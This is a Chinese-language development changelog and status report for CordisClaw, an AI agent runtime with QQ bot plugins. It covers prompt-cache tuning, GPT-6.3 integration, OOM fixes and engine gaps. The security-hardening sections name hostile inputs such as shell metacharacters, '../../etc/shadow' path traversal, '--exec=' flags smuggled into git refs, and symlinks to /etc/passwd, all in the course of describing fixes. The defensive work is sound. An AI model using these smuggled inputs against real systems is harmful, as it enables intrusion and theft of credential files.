  工具新增 `full` 参数（默认 false）。`serve` 的 `kernel status` 直接调用
  `get_kernel_status` 工具，所以操作员看到的 JSON 与模型看到的一致。
- `crates/cordis-runtime/src/selfcheck.rs`：`review_body` 新增"做不到"段落——
  逐条追问**说之前查过吗**（`list_nodes`、`get_kernel_status`、`run_command`），
  查过且确实没有就说查到什么，没查就说是错的；并声明"做不到"和"做得到"一样
  是对世界的主张、需要证据。段落里给出本屏出现次数，并要求在 `changes` 里为
  "反复说不能"给改法（`target` 为 `persona` 或 `memory`）。

**测试**：`invoke_coverage` 用真实 fixtures 建 host，断言 `vision` 插件与
`video_frames` 节点存在且 `agent_accessible=true`、counts 与注册表节点数一致、
默认精简版不含 `filesystem::fs_write`、`full=true` 列出全部节点且保留声明
顺序；同时断言所有 dylib 的 `loaded=false`、`plugin_load_count` 未变化
（没有 `dlopen`）。selfcheck 单测用含三条"做不到"的假 exchange 驱动，断言
提示词带上这段对话、次数与关键词。

### 3.50 按需注入能力清单（2026-12-10）

**缺口**：3.49 的清单只在 agent 主动调 `get_kernel_status` 时出现。模型不知道
自己有哪些节点，于是要么不去调用本来存在的 `vision` / `web` 节点，要么凭想象
说"做不了"。把整份清单每轮塞进 prompt 又会烧 token——清单基本不变。

**改动**：

- `crates/cordis-runtime/src/capability_manifest.rs`：纯函数
  `prepare_capability_notice(capabilities, previous)` 决定本轮该追加什么。
  指纹 = 对 `plugin → agent_accessible node ids` 映射取 sha256；节点列表先
  排序再哈希，因此只改声明顺序不产生增量。`CapabilityMemo` 同时保存指纹和
  节点映射（只有指纹无法算 added/removed）。
- **注入点**：`crates/cordis-agent/src/imp.rs` 的 `AgentSession::respond_loop`
  在 `compact_history` **之后**、组装 `messages` 之前调用
  `backend.capability_notice(self.capability_memo.as_ref())`，由
  `apply_capability_notice` 把消息 push 进 `history`。数据来自 runtime 侧：
  `RuntimeShellAgentBackend` 转发 `AgentToolHost::agent_capability_notice`，
  `RuntimeHost` 实现读 `current_snapshot().capability_notice(previous)`，后者
  读 `RuntimeSnapshot::capabilities(false)`（只读注册表，不 `dlopen`）。
- **格式**：首次
  `[capabilities] N plugins / M callable nodes, all reachable with invoke_plugin(plugin_path, node_id):`
  加每个插件的 `path: id, id` 行；变化时首行
  `[capabilities changed] added: path::id, ...`，有消失项时再加一行
  `removed: path::id, ...`，两侧都为空则不追加。不列 `summary`。消息是普通 `{role:"user", content}`，稳定前缀
  `[capabilities]` / `[capabilities changed]` 就是来源标记，
  `capability_notice_kind` 据此识别。
- **幂等**：`capability_memo: Option<CapabilityMemo>` 存在 `AgentSession` 上
  （随 `AgentSessionSnapshot` 持久化，`serde(default)` 兼容旧快照）。同一
  指纹不追加，所以重试 / canary 重放不会重复；指纹变了但集合没变只刷新 memo。
- **压缩重置**：`install_memory`（摘要成功与截断兜底共用）清空 memo，于是
  压缩后的下一次请求重新追加全量。`AgentSession::reset` 同样清空。
- **节点顺序**：保留插件 `interfaces.json` 的声明顺序（与 3.49 的格式示例一致），
  不按 id 重排；指纹仍对排序副本取哈希。
- **测试**：`capability_manifest` 单测（全量格式、过滤不可调用节点、增量只含
  变化项、集合相同不追加、声明顺序不影响指纹）；`host::tests` 用合成 docs
  验证 `capabilities(false)` 的声明顺序与 `RuntimeSnapshot::capability_notice`；
  `cordis-agent` 用假 backend 跑完整请求（首次全量、二次不追加、注册表变化只
  追增量、重试一次、压缩后重新全量、快照往返）。

### 3.51 搜索不再把整行当结果 + spill 总量上限（2026-12-24）

**事故**：12-15 与 12-19 共四次进程被 OOM 杀（anon-rss 10.4–11.7 GB）。时间上
都紧跟一次 `search_code path=data` / `fs_search path=data/spill`。根因是工具输出
落盘到 `data/spill` 时是**一整行**（最大 48 MB），而两条搜索路径都把文件整个
`read_to_string`，再把匹配到的"行"原样塞进结果，最多 40（kernel）/ 200（filesystem）
条。搜一次 spill 目录即可在内存里堆到数 GB，随后 OOM killer 杀进程——健康行
因此显示"从未收到入站消息"（计数自重启起）。

**改动**：

- `crates/cordis-runtime/src/agent_tools.rs`（`agent_search_code`）与
  `fixtures/plugins/filesystem/src/lib.rs`（`handle_fs_search`）：超过 4 MB 的文件
  在读之前跳过；匹配行截断到 2000 字符并附 `… (N chars)`。小 spill 文件仍可搜。
- `crates/cordis-runtime/src/spill_cleanup.rs`：在按龄清理之后追加总量上限，
  从最旧的文件开始删，直到 `data/spill` 不超过 512 MB；`CORDIS_SPILL_MAX_TOTAL_MB`
  可调，`0` 关闭。只清普通文件，符号链接与目录不参与计数或删除。
- 首次启动清扫：`data/spill` 1.8 GB → 421 MB（swept 107 expired, kept 105）。

**测试**：kernel 搜索（超大文件跳过、长行截断并带长度标记）；filesystem 插件
搜索（同两条）；spill 上限（低于上限不动、超限先删最旧、缺目录、嵌套目录、
符号链接不计数、stat 失败跳过、环境变量开关、`sweep_data_dir` 同时执行两条规则）。

### 3.52 GPT-6.3 接入：temperature 可选（2027-01-01）

**发现**：网关的 GPT-6.3 是 `gpt-6.3-astra`。直连的流式/非流式、`tool_calls`、
`max_tokens=384000` 都通，但带 `temperature` 一律 400
`Unsupported parameter: 'temperature' is not supported with this model`
（GPT-6.1/6.2/6.3 相同）。CordisClaw 的请求体当时无条件带 `temperature`，
摘要请求还写死 0.2，所以只改模型名会立刻打穿。

**改动**：

- `LlmApiConfig.temperature` 改为 `Option<f32>`（`config.rs`）：缺省仍是
  `Some(0.2)`，显式 `temperature: null` 表示不发送该键；快照仍序列化成 null，
  恢复时不会落回缺省值。
- `crates/cordis-agent/src/imp.rs`：主请求与摘要请求都走 `apply_temperature`
  条件写入；摘要改用会话自己的温度，不再硬编码 0.2。
- 测试：config 的缺省/null/快照往返；agent 主请求和摘要请求带/不带温度的用例；
  `host_llm_coverage` 增加从 YAML 一路到 provider 请求体的 `temperature: null`
  集成用例。
- 文档：`docs/configuration.md` 与 `config.example/llm_api.yaml` 注明 null 语义。

**线上试点**：只切 QQ 群 `975594881` 的会话
（`agent-session-1793381492493-1`，config 同步为
`provider: openai / model: gpt-6.3-astra / temperature: null`）；其他群仍用
`deepseek-flash`。重启后恢复 693 个 session，三条服务 healthy；实测该群请求日志
为 `model=gpt-6.3-astra`。GPT-6.3 按 DSML 方言输出调用，kernel 能打捞；但 provider
的 text-only recovery 仍把 DSML 文本当成「没有工具调用」再问两次，所以每个回合
约 3 次上游请求，在 2749 条历史上单次等待 30–60 秒。试点期间模型连续选择
`suspend`，群内没有发出消息。回放（临时数据目录、channel dry-run）验证了工具
调用链路，并出现同一 `qq_send` 被重复发出的现象；这是 DSML 文本 + recovery 的
既有行为，不是换模型引入的。识别修复与 native 协议切换见 3.53。

### 3.53 DSH 式 native 工具协议 + DSML 识别与 kernel 共用 parser（2027-01-01）

**根因**：3.39 把方言改成 `<|DSML|invoke name=…>` 后，provider 的
`content_has_dsml_call` 仍只认上一代 `<|DSML|calls>{…}</|DSML|calls>` JSON 信封。
合法的当前 DSML 调用被判成「纯正文」，provider 于是再问两次；模型把同一调用
重抄，造成 3 倍请求和重复发送。DSH 的 agent loop 直接发 native `tools`，模型回
结构化 `tool-call`，没有 text-only 重试。

**改动**：

- DSML parser 从 `crates/cordis-agent/src/dsml.rs` 挪到
  `crates/cordis-plugin-sdk/src/dsml.rs`，`cordis-agent` 重新导出；kernel 与 provider
  共用同一实现。`content_has_dsml_call` 先调 `dsml::parse`，旧 JSON 信封继续兼容。
- `LlmApiConfig` 增加 `tool_protocol: dsml|native`（缺省 `dsml`，随会话快照）。
  `native` 时 agent loop 把 `AgentToolSpec.parameters` 转成 OpenAI function `tools`
  放进请求体（含 `suspend`），不再注入 DSML system 消息；`dsml` 模式不变。
- 提示词中性化：base prompt 不再写「写 DSML 块 / 没有 native function calling」；
  CLI 入站包装去掉「DSML block」。DSML 专属指令只由 DSML 协议消息承载。
- 测试：parser 单测随文件迁移；config 缺省/native/快照；agent 的 native 请求体
  （tools、无 DSML）与旧 DSML 请求体；provider 的当前方言/旧信封/全角/损坏判定；
  `host_llm_coverage` 增加从 YAML 到 provider 的 native 请求；新增
  `text_only_turn_dsml_current_call` 端到端确认合法 DSML 不再触发恢复。
- 文档：`docs/configuration.md`、`fixtures/plugins/llm_openai/docs/human/overview.md`、
  `docs/rs-files-responsibility.md`。

**验证**：root 与 `llm_openai` 的 clippy 都零 warning；`imp.rs` 6198/6198、
`dsml.rs` 467/467、config 新行均覆盖。GPT-6.3 native replay 的 6 个 turn 全部
`finish_reason=tool_calls`，没有 text-only recovery、没有 DSML salvage，工具调用
（`web_search` / `search_code` / `web_fetch` / `qq_send`）没有重复；对比 DSML
replay 的 3 次恢复与重复 `qq_send`。

**线上**：重建 `llm_openai` 工件（`rebuilt=14`）；群 `975594881` 的会话与全局
config 加 `tool_protocol: native`，重启后恢复 693 个 session、三条服务 healthy。
随后把 `data/sessions/index.json` 绑定的其余 8 个 QQ 群会话也切成
`provider: openai / model: gpt-6.3-astra / temperature: null / tool_protocol: native`
（20:36 重启后生效；飞书会话未动）。回滚备份：
`config/llm_api.yaml.bak-dsml-before-native-20270101`、
`data/session-backups/gpt63-native-20270101/` 与
`data/session-backups/all-qq-gpt63-20270101-final/`。

### 3.54 prompt-cache usage 观测与逐消息 miss（2027-01-01）

**直接探针**：网关的 `/chat/completions` 自动做前缀缓存，300k 前缀首次 miss
（写缓存 `300032`）约 14.97s，第二次 hit（`cached=300023`）约 4.04s，TTL 30 分钟；
流式请求和带 `tools` 的请求同样命中。

**改动**：[llm_openai](/root/CordisClaw/fixtures/plugins/llm_openai/src/lib.rs)
解析最终 SSE chunk 的 `usage`，在 `CORDIS_LLM_DEBUG=1` 时每个上游响应打一行
`prompt_tokens / cached_tokens / cache_write_tokens / completion_tokens /
reasoning_tokens / total_tokens`；新增 `usage_tests`。不改请求行为。

**生产实测**（群 `975594881`，20:57–21:03）：

| 请求 | prompt | cached | cache_write | 耗时 |
|---|---:|---:|---:|---:|
| 重启后首轮 | 237,697 | 0 | 237,694 | 44s |
| 同回合第二次 | 237,920 | 237,694 | 223 | 39s |
| 下一条新消息首轮 | 237,978 | 13,330 | 224,645 | 32s |
| 同回合第二次 | 238,163 | 237,975 | 185 | 39s |
| 再下一条新消息首轮 | 238,230 | 13,330 | 224,897 | 45s |

**结论**：缓存不是没生效；同一回合的后续调用几乎全命中，但**每个新用户消息的首轮只
命中固定的 13,330 个 token，后面约 224k 重新写缓存**，这正是逐消息 cache miss。
真实 prompt 约 238k，本地 `chars/2` 的 317k 是保守高估。即使命中，238k 真实上下文
一次仍需约 39s，说明 cache hit 只省 prefill，长上下文本身的模型成本仍在。

**请求体 diff（21:10–21:12 连抓三条，开 `CORDIS_LLM_DUMP=1`）**：三条请求的
system prompt（32,347 字符）、`tools`（26 个，14,270 字符）和 `messages[0..2762]`
全部逐字节相同，**唯一变化是最后一条 `role:user` 的当前 batch**。这几轮都是
`turn produced no tool call → silent`，agent 没有把上一轮用户消息写进 history，
所以 history 条数一直是 2764。13,330 的命中是稳定的 system prompt/tools 前缀
（无 tools 时约 11,141），不是动态 system prompt 里的某一段。

**受控探针（不带 `cache_control`）**：构造 100 对（约 19k token）完全相同的
user/assistant history，只改最后一条 user；两次都是 `cached=0 / cache_write=19,224`。
带稳定 `prompt_cache_key` 也一样。网关的缓存不是任意公共前缀缓存，而是**只有上一条
请求完整作为前缀时才复用**；同一回合的 tool 后续调用能命中，是因为它确实扩展了上一条
请求。DSH 的 `session.deriveMessages()` 把完整消息日志交给下一请求，request-cache
测试明确断言每条后者是前者的 byte-identical prefix；CordisClaw 的 history 是压缩
transcript（静默轮丢用户消息、tool 轮用可见文本替代 tool_calls/tool 消息、batch
wrapper/notes 被剥掉），所以每条新消息的请求都不是上一条请求的扩展，只剩 system
prompt 能命中。

**早期 `cache_control` 探针（已更正）**：曾在 19k history 上看到 `cache_control`
命中；后来在**全新唯一 history**、system/developer role、正确 GPT-6 字段
（`prompt_cache_options` + `prompt_cache_breakpoint`）、稳定 key、等待 10/60 秒的复测
中，Chat Completions 始终只命中 system/tools（`13,330` / 无 tools 时 `11,141`），
history 约 `19k` 不命中；此前的命中是复用了更早同内容请求留下的 cache entry。
生产 21:44–21:50 的 `cached=13,330` 也是 system/tools；同回合 follow-up 的
`236,346` 来自自动扩展缓存。`cache_control` 不是 GPT-6 Astra 的字段，Chat
Completions 也不按 Codex 规则缓存 history。

**Codex/Responses 规则（最终定位）**：GPT-6 Astra 的 history cache 必须走
`/v1/responses`，system prompt 是 leading **`developer`** input item（不是顶层
`instructions`，也不是 Chat Completions 的 system message），使用
`prompt_cache_options: {"mode":"explicit","ttl":"30m"}`，在最后一条历史 user 的
`input_text` 上放 `prompt_cache_breakpoint: {"mode":"explicit"}`，并带稳定
`prompt_cache_key`。实测：

- 100 对合成历史、`input_tokens=19,427`：call2 `cached=19,317`；
- 生产 2,762 条历史、`input_tokens=231,098`：call2 `cached=230,854`。

**修复（2027-01-01 23:26）**：`llm_openai` 已增加 GPT-6 Responses transport：
`LlmApiConfig.wire_api: responses`（随传输配置 adoption，`gpt-6`/`gpt-5.6+` 才走
Responses，DeepSeek 等模型回退 Chat）；请求转换为 leading developer + Responses
input（user `input_text` / assistant `output_text` / `function_call` /
`function_call_output` / `input_image` / 扁平 tools）；最后一条历史 user 打
`prompt_cache_breakpoint`，带 `prompt_cache_options` 和来自
`AgentBackend.prompt_cache_key()` 的稳定会话 key；Responses SSE/usage 解析回现有
`LlmMessage`/usage 日志。kernel 的 Chat Completions `cache_control` marker 已移除。
上线后通过新二进制直接抽测 30 条真实历史 + 26 tools：call1
`endpoint=/v1/responses prompt=19,764 cached=0 write=19,520`，call2 同前缀
`cached=19,520 write=0`；生产目标群 00:28:48 第一条新消息
`prompt=233,265 cached=0 write=228,086`，00:29:16 第二条（带图）消息
`prompt=235,993 cached=228,086 write=0`，线上复核通过。规则来源：Codex 的
`upgrading-to-gpt-6-astra.md`（`prompt_cache_options.ttl` / cache boundaries）、
Azure 提示缓存文档（`prompt_cache_breakpoint`、leading developer、最多 4 个写入）、
以及 senpi #8569（Astra 只在 leading developer 下缓存，Chat Completions 路径不缓存）。

## 4. 部分完成

### 4.1 Execution engine 有正式入口，数据面验证不足

[runtime-semantics.md](./runtime-semantics.md) 明确写到：

- CPN Net、Router、Actor、Scheduler、`execute_net()` 这些执行语义已经作为库实现完成。
- `execute` CLI 与 `serve execute` 控制面命令可用，返回 `execution_id`、顺序、结果与 metrics。

尚未完成的是把 execution engine 接到更真实的数据流与业务图。

#### 4.1.1 执行引擎内部的已知缺口

以下模块/字段已实现但未接入生产路径，或语义退化：

| 缺口 | 位置 | 详情 |
|---|---|---|
| **`gate.rs` gate policy 未接入主循环** | `execution/gate.rs` | `GatePolicy` 定义了 5 种策略 + `GateDecision`（含 branch cancellation），但 `ExecutionTransitionKind::Gate` 仅做 pass-through；真正的 gate 决策尚未接入令牌就绪检查。 |
| **`ChangeMemory` 未接入生产循环** | `kernel/memory.rs` | 固定容量的变更历史，有完整实现但仅在测试中验证，未被自迭代闭环持久化消费。 |
| **`NodeType` 默认值影响** | SDK `lib.rs` | `NodeType::default()` 为 `Router`，意味着所有未声明 `node_type` 的现有节点将经过 Router overlay（begin_subgraph/commit/rollback）。当前 Router overlay 是透明的，对现有节点无实际影响，但语义上不同于原来的 Task 路径。 |

> 2026-06-05 更新：以下缺口已在本轮闭合——
> - **`NodeType` 贯通管道**：`RegisteredNode` / `RegisteredNetNode` / `ExecutionTransitionSpec` 均携带 `node_type` 字段；`build_execution_net` 使用声明类型而非启发式。
> - **`ExecutionTransitionKind::Gate`** 已添加；`NodeType` 到 `ExecutionTransitionKind` 的映射覆盖全部 4 种类型。
> - **`ArcSpec.required` 强制执行**：`is_transition_ready()` 在检查 join policy 前验证 required 弧。
> - **`KeyedPair` / `KeyedGroup` 语义修复**：`KeyedPair` 要求恰好 2 个输入 place；`KeyedGroup` 要求所有输入 place 非空。
> - **`Terminal` 结束语义**：Terminal 变迁触发后清空 ready 队列，将未完成变迁标记为 Cancelled。
> - **`ActorExecutor` 已移除**（死代码清理）。

### 4.2 Service 生命周期基本接入插件加载

`Service` trait + `ServiceRegistry` + `NodeType::Task` 已实现。
- ✅ 插件加载时自动检测 Task 节点（`NodeRegistry::task_node_fqns()`）并输出诊断日志
- ✅ 插件 reload 时自动停止被移除/变更插件的 services（`reload_internal()` 中调用 `stop_plugin_services()`）
- ✅ startup invoke 的服务由 `RuntimeHost` 的进程内 supervisor 持续监管：端口失联或服务线程归零就在原进程里重新 invoke，连续 3 次失败标记 failing 并退避（见 3.45）。
- ⬜ plugin boot 时自动 `start_service()` 仍需外部 service factory 注册机制；当前可通过 `host.start_service()` 手动启动。

### 4.3 插件封装形态只落地了蓝图的一部分

[design-blueprint.md](./design-blueprint.md) 里的蓝图：`rlib` / `dylib` / `cdylib` / `WASM` / `external process`。

当前落地：
- `dylib` — 内部受控路径，已完成
- JSON artifact + process — 已落地
- `cdylib` / `WASM` / 更完整的 runtime adapter 生态 — 未实现（TODO）

### 4.4 工作流 API：SDK 端已定义，运行时适配层缺失

[async-workflow-api.md](./async-workflow-api.md) 和 `cordis-plugin-sdk/src/workflow.rs` 定义了完整的异步工作流类型系统：

- `WorkflowRuntime` trait — 工作流执行的抽象入口
- `CallSpec` / `JoinSpec` / `RaceSpec` — 调用、汇合、竞速原语
- `EventSpec` — 事件总线等待（无运行时事件总线）
- `SleepSpec` — 定时等待
- `AskUserSpec` — 人工审批（无运行时支持）
- `WaitFuture` — 异步等待句柄

以上类型在 SDK 中有单元测试，但**运行时 `WorkflowRuntime` 适配层完全不存在**。文档明确写"后续在 runtime 侧实现 WorkflowRuntime 适配层，桥接到 execute_net、Router 和 Context 系统"。

### 4.5 金丝雀发布：单一回放已实现，流量分层缺失

当前已有：
- `CanaryReport` / `CanaryVerdict` 类型
- `run_plugin_canary()` — 基于 invocation sample 的单一调用重放
- promote/rollback 判定逻辑
- 回退安全网

尚未完成：
- **流量拆分**（x% 流量走 candidate snapshot）
- **自动晋升**（连续 N 次 canary pass → auto promote）
- **统计信息收集**（延迟分布、错误率对比）
- **真实环境验证**（当前仅重放历史样本，非实时流量）

## 5. 明确未完成（TODO）

### 5.1 Service auto-start on plugin load

- [x] Plugin load 时遍历 `docs.nodes`，对 `node_type: Task` 的节点输出诊断日志（`NodeRegistry::task_node_fqns()`）
- [x] Plugin reload 时调用 `stop_plugin_services()` 停止被移除/变更插件的 services
- [ ] Plugin boot 时自动 `start_service()` 需要 service factory 注册机制（当前手动调用 `host.start_service()`）

### 5.1.1 lib 单测 snapshot root 共享导致并行互踩（2026-07-23 发现，2026-07-24 已闭合）

- [x] 根因：共享 repo fixtures 的测试派生同一 `default_snapshot_root`，boot 无条件删除目录下所有 `snapshot-*`，并行 boot 互删对方 in-flight staging（`rename staging -> target failed`，x86_64-linux 实测 5 例）。修复：snapshot 目录名改为 `snapshot-{pid}-{nanos}`，boot 清理抽为 `cleanup_stale_snapshot_dirs`，按目录名 pid 段经 `lock_pid_is_live`（现 `plugin/artifact.rs`，`kill(pid,0)` 探活；5.2.48 拆出 tooling 后由 `pub(crate)` 放宽为 `pub`，供 `cordis-tooling` 复用）只删已死进程的残留；同进程并行测试线程共享活 pid 不再互删，旧格式 `snapshot-{nanos}` 视为 stale。配套单测 `stale_snapshot_cleanup_keeps_live_pid_dirs`（活 pid 保留 / 已死子进程 pid 删除 / 旧格式删除 / 非 snapshot 目录与普通文件不动）。CI 的 `--test-threads=1` 串行开关随之移除。

### 5.1.2 会话组织树的待补（2026-11-13，第一项 2026-11-18 闭合）

- [x] **迭代会话的真实发起者**（2026-11-18）— `agent_request_iteration` 带上调用方
  `session_id`，经 `IterationRunner::iterate(..., origin_session_id)` 传到
  `start_iteration_session`，迭代会话挂到真正发起它的前台会话下；发起方未知/已失效
  时回落主会话。详见 3.42。
- [ ] **"活着"的可靠判据** — 现在用"本进程启动 / 注册地址 / 跑过 turn"
  （`SessionNode.live`）近似。重启后尚未说过话的历史会话对 `my_team` 不可见，
  直到它被渠道重新注册或跑一轮；这是可接受的收敛，但不是线程级真实存活。
  若将来需要恢复会话立即可达，应改为"快照里的 agent 可恢复且未被淘汰"这类
  判据，而不是进程内标记。

### 5.2 执行引擎缺口闭合（2026-06-05 大部分已闭合）

- [x] **`gate.rs` 接入执行路径** — `ExecutionTransitionKind::Gate` 变体已添加；gate 节点在触发时 pass-through（Success）
- [x] **`ArcSpec.required` 强制执行** — `is_transition_ready()` 在 join policy 前验证 required 弧
- [x] **`KeyedPair` / `KeyedGroup` 真正的键控匹配** — `KeyedPair` 要求恰好 2 个输入；`KeyedGroup` 要求所有输入
- [x] **`NodeType::Gate` 映射到执行模型** — `build_execution_net` 使用声明的 `node_type` 设置 `ExecutionTransitionKind`
- [x] **`Terminal` 节点实现结束语义** — Terminal 变迁后停止引擎，标记未完成变迁为 Cancelled
- [x] **`ActorExecutor` 已移除** — 死代码清理完成

### 5.2.1 Verifier 安全硬化（2026-07-17 已闭合）

- [x] **命令注入**（P0-1）— `bash -lc` 被换成 `shell_words::split` + `Command::new(argv[0])`；`;`、``` ` ```、`$(...)`、重定向等 shell 元字符不再被解释为语法。`kernel/verifier.rs::run_shell_command`。
- [x] **命令超时**（P0-1）— 每条 verifier 命令有 10 分钟默认 wall-clock 超时；到点 kill + wait。防止恶意 `sleep infinity` 或死锁 `cargo test` 卡住 iteration 管道。
- [x] **无命令等于 rubber-stamp**（P0-2）— 全部 stage 均 `Skipped` 时 `tests_passed = false` 且 `quality_score = 0`。至少要有一个 stage 真的 execute 才可能 Pass。
- [x] **Verify/Promote TOCTOU**（P0-3）— `VerificationReport.source_tree_hash` 记录 verify 时的 sha256；`finalize_plugin_iteration` 在 `promote_candidate` 前重算并比对，不匹配则强制 rollback。基线哈希本身失败（不可读文件 / 悬空符号链接 / 权限不足）不再被 `.ok()` 静默吞掉：`VerificationReport.hash_error` 记录失败原因，`detect_plugin_source_drift` 据此把 `Pass` 降级为 rollback（与 promote 前 rehash 失败同等待遇，2026-08-09 补）。
- [x] **Plugin verifier 目标错位**（P0-4）— `verify_plugin_iteration` 传入 `VerifyOptions::candidate_invoker`，`plugin:` 命令走 staged candidate snapshot 而非 live registry；`plugin:` 命令缺失 `candidate_invoker` 时直接返回 `InvalidArgument`（"verification requires a candidate plugin invoker when plugin: commands are present"），不再回退加载 live `PluginInvoker`（2026-08-09 补）。

### 5.2.5 Web/SSRF/Session 硬化（2026-07-17 已闭合）

- [x] **Web / Vision SSRF**（P0-22）— 抽出 `ip_is_forbidden` + `check_url_safety`，对每个 URL 做 scheme + host + DNS 双重检查；覆盖 loopback / RFC1918 / CGNAT (100.64/10) / link-local (169.254/16, 含 AWS metadata) / IPv6 ULA / IPv6 link-local / IPv4-mapped IPv6 / 0.0.0.0/8。web 用自定义 `reqwest::redirect::Policy` 每一跳都重新校验；vision 关闭 redirect (`redirects(0)`) 保守 fail。
- [x] **QQ webhook X-Signature 校验**（P0-23）— `/onebot/event` 现在验证 OneBot v11 `X-Signature: sha1=<hex>` HMAC-SHA1；access_token 已配置时必过，缺 token 才 fall-back 警告接受。用 `subtle::ConstantTimeEq` 常量时间比较避免 timing side channel。
- [x] **QQ token 落盘权限**（P0-24）— `save_runtime_config` 在 Unix 上用 `OpenOptions::mode(0o600)` 创建；不再有 world-readable 窗口。
- [x] **API key 不落盘**（P0-25）— `LlmApiConfig.api_key` 加 `#[serde(skip_serializing)]`；session 快照 / shutdown memory 都不再写出这个字段。`auto_save_session` 建目录后 chmod 0o700。
- [x] **`save_draft_and_revert` 保留 untracked**（P0-26）— 不再无条件 `git clean -fd -- plugins/`；untracked 文件被 `git mv` 到 `.cordis-drafts/untracked-<ts>-<reason>/` 保留；`git checkout` 只 revert tracked 修改。用户还没 add 的新文件不再被吞。
- [x] **Vision OCR temp file 冲突**（P0-27）— 文件名从 `cordis_ocr_<pid>.<ext>` 改为 `cordis_ocr_<pid>_<seq>_<nanos>.<ext>`；同进程并发 OCR 不再互相覆盖。

### 5.2.4 Kernel↔Plugin 边界收敛（2026-07-17 已闭合）

- [x] **`agent_run_command` 去 shell**（P0-17）— 从 `sh -c command` 改为 `shell_words::split` + `Command::new(argv[0]).args(...)`；`;`、``` ` ```、`$(...)`、重定向、管道 全部丧失特殊语义，Agent 工具面不再暴露 shell-injection 面。（2026-12-05 以 `run_command` 工具重新暴露时仍走这条 argv 直派路径，见 3.48。）
- [x] **Git 插件 argv 硬化**（P0-18）— 新增 `is_safe_ref` / `is_safe_hash` 拒绝首字符 `-` 与非 `[A-Za-z0-9_./-]` 字符；`git_reset` / `git_rebase` 的 `target` / `onto`、`git_cherry_pick` 的 commit hash 全部经过该校验，`--exec=…` / `--pathspec-from-file=…` 等无法作为 flag 传入 git。`git_add` 在自定义 paths 分支加显式 `--` 分隔符，`-p` / `--interactive` 之类的 path 只能是 pathspec。`validate_commit_message` 删除误伤合法词的子串禁词，Message 是单个 argv 元素，git 从不解析其中的 `--force`。
- [x] **Filesystem / Git 白名单不再静默降级**（P0-19）— `canonicalize` 失败时不再退回未规范化路径。新增 `canonicalise_for_whitelist` / `validate_path_in_root` 的深度 ancestor 解析：路径不存在时 canonicalize 最深的存在祖先再拼 tail；两侧都失败则 fail-closed。`../../etc/shadow` 之类的构造再无绕过。
- [x] **Plugin iteration symlink 逃逸**（P0-20）— `PluginEditExecutor::execute` 在写入前调用新 helper `resolve_under_workspace`：canonicalize 结果必须仍在 workspace_root 下。plugins 内的 symlink 指向 `/etc/passwd` 之类无法被写入。
- [x] **Verifier shell 拼接**（P0-21）— 已随 A 批 P0-1 修复。`discover_rust_workspace_manifest` 输出的字符串被 `shell_words` 解析成 argv，空格 / `$` / `;` 无法被解释。

### 5.2.58 只读群只看不说：disabled 群入站不调模型（2026-11-09）

**语义**（用户原话）："可以让它看，但是不要让它发言"。`enabled=false` 的群照常收消息、
照常进该会话的 history，但**根本不起轮**——不调 provider、不产生回复；被禁言的群仍照常
起轮（能看、能想、能读历史），只是 `qq_send` 被拒。两种"不能说话"都在发送端再拦一次，
防"一轮中途被关 / 被禁言"的竞态。

**为什么把拦截点前移**：旧方案在 `qq_send` 拒绝，模型仍会为一个注定不能发言的群付一次
完整 LLM 轮次；只读群的正确代价是零模型调用。

**改动**：
- qq 插件 `build_envelope` 新增 `policy_enabled: bool`。它是**渠道事实**，只交给 runtime
  决定唤醒与否；不进 `notes` 文案，也不进 history。只读群的短消息不再被
  `should_process` 噪音过滤丢掉（`should_trigger`）：它们不会起轮，但属于 history。
- CLI inbox（`crates/cordis-cli/src/main.rs`）新增 `batch_is_read_only`：整批
  `policy_enabled=false` 时调 `host.agent_ingest(&sid, &combined)` 后 `continue`，不进入
  LLM 分支；混合批（策略刚翻转）只要有一条 allowed 仍按正常轮次。`AgentEnvelope` 的
  `policy_enabled` 缺省 `true`，所以 feishu 等不认识该字段的渠道行为不变。
- kernel：`AgentSessionApi::ingest_user_message` 只追加一条 user 消息（无 assistant
  回复），`RuntimeHost::agent_ingest` 写完 history 立即 `auto_save_session`；`trim_history`
  从 `remember_exchange` 提取复用；它只做条数极端兜底，体积由 `compact_history` 按 token 压缩
  （见 5.2.59）。
- 发送端防线：`qq_send` / `qq_system_notify` 在 `send_group_msg` 之前依次检查
  `enabled` 与当轮禁言探测。拒绝文案分别是
  `read-only channel: reply policy is disabled for group <id>; you can read but must not send.`
  与 `muted in group <id> until <HH:MM> (N minutes left).`，都带
  `Do not retry this turn — end with suspend.`，且都不发 `send_group_msg`。
- 禁言探测改三态 `NotMuted | Muted(until) | Unknown`，30 秒 TTL 缓存；每次发送前重探：
  `shut_up_timestamp == 0` 清掉记录，未来时间戳记为禁言，探测失败（`Unknown`）放行。
  删掉了"探测失败就记 10 分钟假禁言"的旧分支；`[muted: …]` notes 只来自确认过的
  `Muted` 记录，解禁后下一轮自动消失。
- 数据：`data/qq_reply_policies.json` 的 `mode` 迁移为 `enabled`
  （quiet/one_on_one→false，balanced/chatty→true），迁移前已备份为
  `data/qq_reply_policies.json.bak-20261109-010303`。默认
  `enabled=false`：没有显式 `enabled=true` 的群一律只读。旧 `mode` 入参仍作为兼容别名
  （quiet/one_on_one→false，balanced/chatty→true），新写入一律用 `enabled`。
- docs：历史条目（5.2.43 / 5.2.45 / 5.2.46）里的 quiet/balanced/chatty/one_on_one 是旧
  `mode` 名，现仅作兼容别名；现行行为统一用 enabled/disabled 描述。

**验证**：`cargo clippy --workspace --all-targets -- -D warnings` 零 warning；qq 插件
`95` 单测、`cordis-agent` `111` 单测、`cordis-runtime` `983` 单测、`cordis-cli` `54`
bin 单测全绿（`cordis-cli` 没有 lib target，`--lib` 会报
`no library targets found`）。新增测试覆盖：disabled 群 `qq_send` 被拒且不触网、muted
被拒并带分钟数、禁言从未来变 0 后能发、探测失败放行、30 秒探测缓存命中/过期、只读批只写
history 且 provider 调用次数为 0、启用后下一轮能看到之前的历史、`qq_system_notify` 的
disabled/muted/send-failure/config-url 回落分支、私聊不受群策略影响。新增生产代码行经
`cargo llvm-cov -p qq --lib` / `-p cordis-agent --lib` / `-p cordis-runtime --lib` 核对
均有覆盖（qq 插件整体基线仍非 100%，`handle_qq_get_group_info` 等历史函数未在本批新增
测试；本批新增行无未覆盖）。

**遗留**：
- `data/qq_reply_policies.json` 里 975594881 的自由文本仍写着"先按 quiet"，现在只作为
  人工备忘保留（该群 `enabled=false`，文本不会到达模型；将来开启前应改写）。
- 禁言探测发生在**发送前**；如果模型完全信任上一轮的 `[muted: …]` 而不尝试发送，就不会
  触发重探。提示词已改成"本轮最多试一次，被拒即 suspend"，让每轮都有一次探测机会。
- `cargo test -p cordis-cli --lib` 没有 lib target（该 crate 只有 `src/main.rs`），实际
